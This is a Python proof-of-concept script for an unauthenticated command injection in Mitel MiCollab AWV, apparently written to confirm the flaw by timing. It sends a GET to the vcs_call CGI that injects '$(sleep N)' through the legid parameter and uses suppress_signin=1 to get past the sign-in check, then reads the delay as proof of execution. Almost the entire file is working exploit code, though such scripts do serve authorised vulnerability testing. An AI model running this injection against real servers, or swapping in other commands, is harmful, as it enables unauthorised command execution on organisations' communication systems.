#!/usr/bin/env python3
"""CVE-2026-146888 - Mitel MiCollab AWV unauthenticated command injection (time-based PoC).

Sends a single GET to the AWV vcs_call CGI with a `sleep` payload in the
`legid` parameter and `suppress_signin=1`, then measures the response time.

For authorised testing only.
"""
import argparse
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

EXIT_VULN, EXIT_NOT_VULN, EXIT_UNDET = 0, 1, 2


def build_url(base, call_id, sleep):
    q = urllib.parse.urlencode({
        "action": "hold",
        "calltype": "conference",
        "call_callid": call_id,
        "legid": "$(sleep %d)" % sleep,
        "suppress_signin": "1",
    })
    return base.rstrip("/") + "/awcuser/cgi-bin/vcs_call?" + q


def main():
    ap = argparse.ArgumentParser(
        description="CVE-2026-146888 Mitel MiCollab AWV time-based command injection PoC")
    ap.add_argument("host", help="MiCollab base URL or hostname, e.g. https://micollab.example.com")
    ap.add_argument("--call-id", required=True,
                    help="valid active conference call identifier (call_callid)")
    ap.add_argument("--sleep", type=int, default=10, help="sleep seconds in the payload (default: 10)")
    ap.add_argument("--timeout", type=float, default=None,
                    help="HTTP timeout in seconds (default: sleep + 30)")
    args = ap.parse_args()

    host = args.host if "://" in args.host else "https://" + args.host
    url = build_url(host, args.call_id, args.sleep)
    timeout = args.timeout if args.timeout else args.sleep + 30

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE  # MiCollab uses a self-signed certificate by default

    req = urllib.request.Request(url, headers={"User-Agent": "cve-2026-146888-poc"})
    start = time.monotonic()
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as r:
            status = r.status
            body = r.read()
    except urllib.error.HTTPError as e:
        status = e.code
        body = e.read()
    except Exception as e:
        print("UNDETERMINED: request failed: %s" % e)
        return EXIT_UNDET
    elapsed = time.monotonic() - start
    text = body.decode("utf-8", "replace")

    print("HTTP %d, %d bytes, %.2f s" % (status, len(body), elapsed))

    if elapsed >= args.sleep * 0.9:
        print("VULNERABLE: response delayed by %.2f s - sleep payload executed" % elapsed)
        return EXIT_VULN

    if status != 200:
        print("UNDETERMINED: unexpected HTTP status %d" % status)
        return EXIT_UNDET
    if "Signin cookies invalid" in text or 'code="1500"' in text:
        print("NOT VULNERABLE: sign-in check rejected the request (code 1500)")
        return EXIT_NOT_VULN
    if "Call ID invalid" in text or 'code="4015"' in text:
        print("UNDETERMINED: the server rejected the conference call identifier (code 4015). "
              "Re-run with a valid active conference call identifier (--call-id).")
        return EXIT_UNDET
    print("UNDETERMINED: no delay and no known error signature")
    return EXIT_UNDET


if __name__ == "__main__":
    sys.exit(main())
